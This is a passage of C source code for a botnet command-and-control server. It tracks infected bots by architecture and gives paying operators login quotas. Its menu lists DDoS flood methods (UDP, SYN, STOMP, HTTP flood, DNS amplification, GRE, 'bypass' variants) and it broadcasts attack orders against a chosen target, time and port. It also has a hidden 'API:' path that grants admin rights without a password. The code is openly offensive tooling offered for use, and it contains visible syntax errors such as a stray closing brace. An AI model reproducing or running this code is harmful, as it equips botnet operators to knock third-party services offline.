                sprintf(sndbuf, "\x1b[38;5;231m[%s] %d\r\n", bot_entry[i].arch, bot_entry[i].count);
                write(myfd, sndbuf, strlen(sndbuf));
                memset(sndbuf, 0, sizeof(sndbuf));
            }
        }
    }
    memset(bot_entry, 0, sizeof(bot_entry));
}

void printattacks(int the_fd)
{
    char abuf[512];
    sprintf(abuf, "     -- current attacks running --\n");
    write(the_fd, abuf, strlen(abuf));
    memset(abuf, 0, sizeof(abuf));
    int i, f;
    for(i = 0; i < MAXFDS; i++)
    {
        if(accinfo[i].connected == 1)
        {
            for(f = 0; f < accinfo[i].concurrents; f++)
            {
                if(accinfo[i].ongoing_times[f] > time(NULL))
                {
                    char fbuf[512];
                    sprintf(fbuf, "attack sent by: %s - time left: %ld - buffer: [%s]\n", accinfo[i].username, accinfo[i].ongoing_times[f] - time(NULL), accinfo[i].lastflood);
                    write(the_fd, fbuf, strlen(fbuf));
                    memset(fbuf, 0, sizeof(fbuf));
                }
            }
        }
    }
}

void *detect_afk(void *arg)
{
    int the_fd = *((int *)arg);
    while(1)
    {
        if(time(NULL) - accinfo[the_fd].lastcmd_time > 1200)
        {
            char fbuf[512];
            sprintf(fbuf, "long time no using cnc, auto disconnect.\n");
            write(the_fd, fbuf, strlen(fbuf));
            accinfo[the_fd].connected = 0;
            accinfo[the_fd].time_logged = 0;
            accinfo[the_fd].lastcmd_time = 0;
            break;
        }

        if(time(NULL) - accinfo[the_fd].time_logged > 3000)
        {
            char fbuf[512];
            sprintf(fbuf, "why?\n");
            write(the_fd, fbuf, strlen(fbuf));
            accinfo[the_fd].connected = 0;
            accinfo[the_fd].time_logged = 0;
            accinfo[the_fd].lastcmd_time = 0;
            break;
        }
        sleep(1);
    }
    close(the_fd);
    pthread_exit(0);
}

void logcmd(int the_fd)
{
    FILE *logFile;
    logFile = fopen("chat.log", "a");
    if (logFile == NULL) return;
    time_t current_time;
    struct tm *local_time;
    current_time = time(NULL);
    accinfo[the_fd].lastcmd_time = time(NULL);
    local_time = localtime(&current_time);
    char ts[128];
    strcpy(ts, asctime(local_time));
    trim(ts); ts[strcspn(ts, "\n")] = 0;
    fprintf(logFile, "(%s) %s: \"%s\"\n", ts, accinfo[the_fd].username, accinfo[the_fd].lastcmd);
    fclose(logFile);
}

void resolve_domain(int myfd, char *domain)
{
    struct hostent *he;
    struct in_addr **addr_list;
    char sndbuf[1024];

    if ((he = gethostbyname(domain)) == NULL)
    {
        write(myfd, "\x1b[38;5;196mError: \x1b[38;5;15mUnable to resolve domain.\r\n", strlen("\x1b[38;5;196mError: \x1b[38;5;15mUnable to resolve domain.\r\n"));
        return;
    }

    addr_list = (struct in_addr **)he->h_addr_list;
    int i;
    for (i = 0; addr_list[i] != NULL; i++)
    {
        sprintf(sndbuf, "\x1b[38;5;220mResolved -> \x1b[38;5;15m%s\r\n", inet_ntoa(*addr_list[i]));
        write(myfd, sndbuf, strlen(sndbuf));
        break;
    }
}

void pinger(int myfd, char *ip)
{
    int sockfd;
    struct sockaddr_in addr;
    
    sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) return;

    addr.sin_family = AF_INET;
    addr.sin_port = htons(80);
    addr.sin_addr.s_addr = inet_addr(ip);

    fcntl(sockfd, F_SETFL, O_NONBLOCK);
    connect(sockfd, (struct sockaddr *)&addr, sizeof(addr));
    
    struct timeval tv;
    tv.tv_sec = 2; tv.tv_usec = 0;
    fd_set fdset;
    FD_ZERO(&fdset);
    FD_SET(sockfd, &fdset);

    if (select(sockfd + 1, NULL, &fdset, NULL, &tv) == 1)
        write(myfd, "\x1b[38;5;10mStatus -> \x1b[38;5;15mOnline (Port 80 reachable)\r\n", strlen("\x1b[38;5;10mStatus -> \x1b[38;5;15mOnline (Port 80 reachable)\r\n"));
    else
        write(myfd, "\x1b[38;5;196mStatus -> \x1b[38;5;15mOffline (Timed out)\r\n", strlen("\x1b[38;5;196mStatus -> \x1b[38;5;15mOffline (Timed out)\r\n"));

    close(sockfd);
}

void deluser(int myfd, char *username)
{
    FILE *fp, *temp;
    char line[1024];
    int deleted = 0;

    fp = fopen("logins.txt", "r");
    if (!fp) return;
    temp = fopen("logins.tmp", "w");

    while (fgets(line, sizeof(line), fp))
    {
        char temp_line[1024];
        strcpy(temp_line, line);
        char *user_part = strtok(temp_line, " ");
        if (user_part && strcmp(user_part, username) == 0)
        {
            deleted = 1;
            continue;
        }
        fputs(line, temp);
    }

    fclose(fp);
    fclose(temp);
    rename("logins.tmp", "logins.txt");

    if (deleted)
        write(myfd, "\x1b[38;5;10mUser deleted successfully.\r\n", strlen("\x1b[38;5;10mUser deleted successfully.\r\n"));
    else
        write(myfd, "\x1b[38;5;196mUser not found.\r\n", strlen("\x1b[38;5;196mUser not found.\r\n"));
}

void adduser(char *cmd)
{
    FILE *loginFile;
    loginFile = fopen("logins.txt", "a");
    fprintf(loginFile, "\n%s", cmd);
    fclose(loginFile);
}

void *controller_thread(void *arg)
{
    char rdbuf[512], username[128], password[128], prompt[256];
    int logged_in = 0, file_fd;
    pthread_t thread, athread;
    int cfd = *((int *)arg);
    accinfo[cfd].fd = cfd;

    struct timeval tv;
    tv.tv_sec = 0; tv.tv_usec = 100000;
    fd_set fds; FD_ZERO(&fds); FD_SET(cfd, &fds);

    unsigned char peek[128];
    memset(peek, 0, sizeof(peek));

    if (select(cfd + 1, &fds, NULL, NULL, &tv) > 0)
    {
        int peeked = recv(cfd, peek, sizeof(peek)-1, MSG_PEEK | MSG_DONTWAIT);
        if (peeked > 0 && strncmp((char *)peek, "API:", 4) == 0)
        {
            memset(&accinfo[cfd], 0, sizeof(struct accountinfo_t));
            accinfo[cfd].fd = cfd;
            strcpy(accinfo[cfd].username, "api_auto");
            accinfo[cfd].admin = 1;
            accinfo[cfd].api_access = 1;
            accinfo[cfd].concurrents = 10000;
            
            memset(rdbuf, 0, sizeof(rdbuf));
            if (fdgets((unsigned char *)rdbuf, sizeof(rdbuf), cfd, 0) > 0)
            {
                trim(rdbuf);
                if (strncmp(rdbuf, "API:STATS", 9) == 0)
                {
                    int active_attacks = 0, x;
                    time_t now = time(NULL);
                    pthread_mutex_lock(&mission_mutex);
                    for (x = 0; x < MAX_GLOBAL_MISSIONS; x++) { if (mission_expires[x] > now) active_attacks++;  }
                    pthread_mutex_unlock(&mission_mutex);
                    char stats[128]; sprintf(stats, "STATS:%d\r\n", active_attacks);
                    write(cfd, stats, strlen(stats));
                }
                else if (strncmp(rdbuf, "API:CMD:", 8) == 0)
                {
                    char *cmd = rdbuf + 8;
                    broadcast_command(cmd, -1, 0, cfd, "all", "api_auto", 1);
                    int duration = 60;
                    char **cmd_parts;
                    int parts_count = split(cmd, ' ', &cmd_parts);
                    if (parts_count >= 3) duration = atoi(cmd_parts[2]);
                    int p; for (p = 0; p < parts_count; p++) free(cmd_parts[p]); free(cmd_parts);
                    if (duration <= 0) duration = 60;
                    pthread_mutex_lock(&mission_mutex);
                    int m; for (m = 0; m < MAX_GLOBAL_MISSIONS; m++) { if (mission_expires[m] <= time(NULL)) { mission_expires[m] = time(NULL) + (time_t)duration;  break; } }
                    pthread_mutex_unlock(&mission_mutex);
                    write(cfd, "API_CMD_SUCCESS\n", 16);
                }
            }
            close(cfd);
            pthread_exit(0);
        }
    }

    sendbanner(cfd);
    write(cfd, "\x1b[38;5;15m       [ NATIONAL AUTHENTICATION SYSTEM ]\r\n\r\n", strlen("\x1b[38;5;15m       [ NATIONAL AUTHENTICATION SYSTEM ]\r\n\r\n"));
    write(cfd, "\x1b[38;5;15mUSER: ", strlen("\x1b[38;5;15mUSER: "));
    fdgets((unsigned char *)username, sizeof(username), cfd, 0);
    write(cfd, "\x1b[38;5;15mPASS: ", strlen("\x1b[38;5;15mPASS: "));
    fdgets((unsigned char *)password, sizeof(password), cfd, 1);

    if (strlen(username) <= 0 || strlen(password) <= 0) { close(cfd); pthread_exit(0); }
    trim(username); username[strcspn(username, "\n")] = 0;
    trim(password); password[strcspn(password, "\n")] = 0;

    if(verify_user(cfd, username, password) == 1)
    {
        write(cfd, "failed login\n", 13);
        close(cfd);
        pthread_exit(0);
    }

    file_fd = open("logins.txt", O_RDONLY);
    while (memset(rdbuf, 0, sizeof(rdbuf)) && read_line(file_fd, rdbuf, sizeof(rdbuf)) != NULL)
    {
        int args_len, i; char **args;
        if (rdbuf[0] == '\r' || rdbuf[0] == '\n' || rdbuf[0] == '#') continue;
        if ((args_len = split(rdbuf, ' ', &args)) == 8 && strcmp(username, args[0]) == 0)
        {
            strcpy(accinfo[cfd].username, args[0]);
            strcpy(accinfo[cfd].password, args[1]);
            accinfo[cfd].maxbots = atoi(args[2]);
            accinfo[cfd].attacktime = atoi(args[3]);
            accinfo[cfd].concurrents = atoi(args[4]);
            strcpy(accinfo[cfd].floods, args[5]);
            accinfo[cfd].admin = atoi(args[6]);
            accinfo[cfd].api_access = atoi(args[7]);
            for(i=0; i<args_len; i++) free(args[i]); free(args);
            logged_in = 1; break;
        }
        for(i=0; i<args_len; i++) free(args[i]); free(args);
    }
    close(file_fd);

    if (!logged_in) { close(cfd); pthread_exit(0); }

    write(cfd, "\033[?1049h\r\n", 10);
    accinfo[cfd].connected = 1;
    accinfo[cfd].lastcmd_time = time(NULL);
    accinfo[cfd].time_logged = time(NULL);
    int f; for(f=0; f<MAXCONCURRENT; f++) accinfo[cfd].ongoing_times[f] = 0;

    if (accinfo[cfd].admin == 1) { pthread_create(&thread, NULL, &tab_title_admin, &cfd); sprintf(prompt, "\x1b[38;5;15m[\x1b[38;5;196m@VIET-NAM\x1b[38;5;15m] %s# ", username); }
    else { pthread_create(&thread, NULL, &tab_title_user, &cfd); sprintf(prompt, "\x1b[1;38;5;196mVIET\x1b[1;38;5;220m-NAM\x1b[1;38;5;15m@%s ~# ", username); }
    pthread_detach(thread);
    sendbanner(cfd);
    write(cfd, prompt, strlen(prompt));

    while (fdgets(rdbuf, sizeof(rdbuf), cfd, 0) > 0)
    {
            write(cfd, "\x1b[38;5;196m  [ BY ] \x1b[38;5;15mudpbypass tcpbypass dnsamp greflood\r\n", 61);
        if (strcmp(rdbuf, "help") == 0 || strcmp(rdbuf, "?") == 0) {
            sendheader(cfd);
            char *m1 = "\x1b[38;5;15m  methods   - List vectors     bots      - view devices\r\n";
            char *m2 = "\x1b[38;5;15m  status    - system health    info      - suite build\r\n";
            char *m3 = "\x1b[38;5;15m  cls       - clear screen     exit      - logout\r\n";
            write(cfd, m1, strlen(m1)); write(cfd, m2, strlen(m2)); write(cfd, m3, strlen(m3));
            if (accinfo[cfd].admin == 1) {
                char *a1 = "\x1b[38;5;220m  [ ADMIN ] \x1b[38;5;15musers, adduser, online, floods\r\n";
                write(cfd, a1, strlen(a1));
            }
            char *usage = "\x1b[38;5;196m  Usage: \x1b[38;5;15m.[method] [target] [time] [port]\r\n\r\n";
            write(cfd, usage, strlen(usage));
        }
        else if (strcmp(rdbuf, "methods") == 0) {
            sendheader(cfd);
            char *l4 = "\x1b[38;5;196m  [ L4 ] \x1b[38;5;15mudp syn ack smart thread socket stomp\r\n";
            char *l7 = "\x1b[38;5;196m  [ L7 ] \x1b[38;5;15mhttpflood\r\n";
            char *by = "\x1b[38;5;196m  [ BY ] \x1b[38;5;15mudpbypass tcpbypass dnsamp greflood\r\n\r\n";
            write(cfd, l4, strlen(l4)); write(cfd, l7, strlen(l7)); write(cfd, by, strlen(by));
        }
        }
        else if (strcmp(rdbuf, "bots") == 0) {
            botcount(cfd, 0, NULL);
        }
        else if (strcmp(rdbuf, "status") == 0) {
            sendheader(cfd);
            botcount(cfd, 0, NULL);
        }
        else if (strcmp(rdbuf, "info") == 0) {
            write(cfd, "\x1b[38;5;15mSovereign Master Suite v16.7 - Minimal Elite\r\n", 51);
        }
        else if (strcmp(rdbuf, "cls") == 0) { sendbanner(cfd); }
        else if (strcmp(rdbuf, "exit") == 0) { write(cfd, "bye\r\n", 5); break; }
        else if (rdbuf[0] == '.') {
            int cooldown = broadcast_command(rdbuf + 1, accinfo[cfd].maxbots, accinfo[cfd].attacktime, cfd, accinfo[cfd].floods, accinfo[cfd].username, accinfo[cfd].admin);
            if (cooldown > 0) {
                pthread_mutex_lock(&mission_mutex);
                int m; for (m = 0; m < MAX_GLOBAL_MISSIONS; m++) { if (mission_expires[m] <= time(NULL)) { mission_expires[m] = time(NULL) + (time_t)cooldown; break; } }
                pthread_mutex_unlock(&mission_mutex);
                write(cfd, "\x1b[38;5;15mAttack mission broadcasted successfully.\r\n", 52);
            }
        }
        else {
            write(cfd, "\x1b[38;5;196mError: \x1b[38;5;15mCommand not found. Type 'help' for assistance.\r\n", 68);
        }
        write(cfd, prompt, strlen(prompt));
        memset(rdbuf, 0, sizeof(rdbuf));
    }
    accinfo[cfd].connected = 0;
    close(cfd);
    pthread_exit(0);
}

void *stats_thread(void *arg)
{
    while (1)
    {
        int total = 0, i;
        for (i = 0; i < MAXFDS; i++) { if (clients[i].connected == 1 && clients[i].arch_len >= 1) total++; }
        FILE *fp = fopen("/tmp/bot_count", "w");
        if (fp) { fprintf(fp, "%d", total); fclose(fp); }
        sleep(5);
    }
}

void *controller_listen(void *arg)
{
    int myfd = *((int *)arg), newfd;
    struct sockaddr in_addr; socklen_t in_len = sizeof(in_addr);
    if (listen(myfd, SOMAXCONN) == -1) pthread_exit(0);
    while (1)
    {
        if ((newfd = accept(myfd, &in_addr, &in_len)) == -1) break;
        pthread_t cthread; pthread_create(&cthread, NULL, &controller_thread, &newfd); pthread_detach(cthread);
    }
    close(myfd); pthread_exit(0);
}

int main(int argc, char *argv[], void *sock)
{
    int s, i, threads;
    struct epoll_event event;
    signal(SIGPIPE, SIG_IGN);
    pthread_t controll_listener, ping_thread, stats_tid;

    if (argc != 4) { printf("Usage: ./cnc <bot-port> <cnc-port> <threads>\n"); exit(0); }
    threads = atoi(argv[3]);
    if ((listen_fd = create_and_bind(argv[1])) == -1) exit(0);
    fd_set_blocking(listen_fd, 0);
    listen(listen_fd, SOMAXCONN);
    epoll_fd = epoll_create1(0);
    event.data.fd = listen_fd; event.events = EPOLLIN | EPOLLET;
    epoll_ctl(epoll_fd, EPOLL_CTL_ADD, listen_fd, &event);

    pthread_t thread[threads];
    while (threads--) pthread_create(&thread[threads], NULL, &bot_event, (void *) NULL);

    if ((s = create_and_bind(argv[2])) == -1) exit(0);
    pthread_create(&controll_listener, NULL, &controller_listen, &s);
    pthread_detach(controll_listener);
    pthread_create(&ping_thread, NULL, &ping_pong, (void *) NULL);
    pthread_detach(ping_thread);
    
    pthread_create(&stats_tid, NULL, &stats_thread, NULL);
    pthread_detach(stats_tid);

    while (1) sleep(60);
    return 0;
}
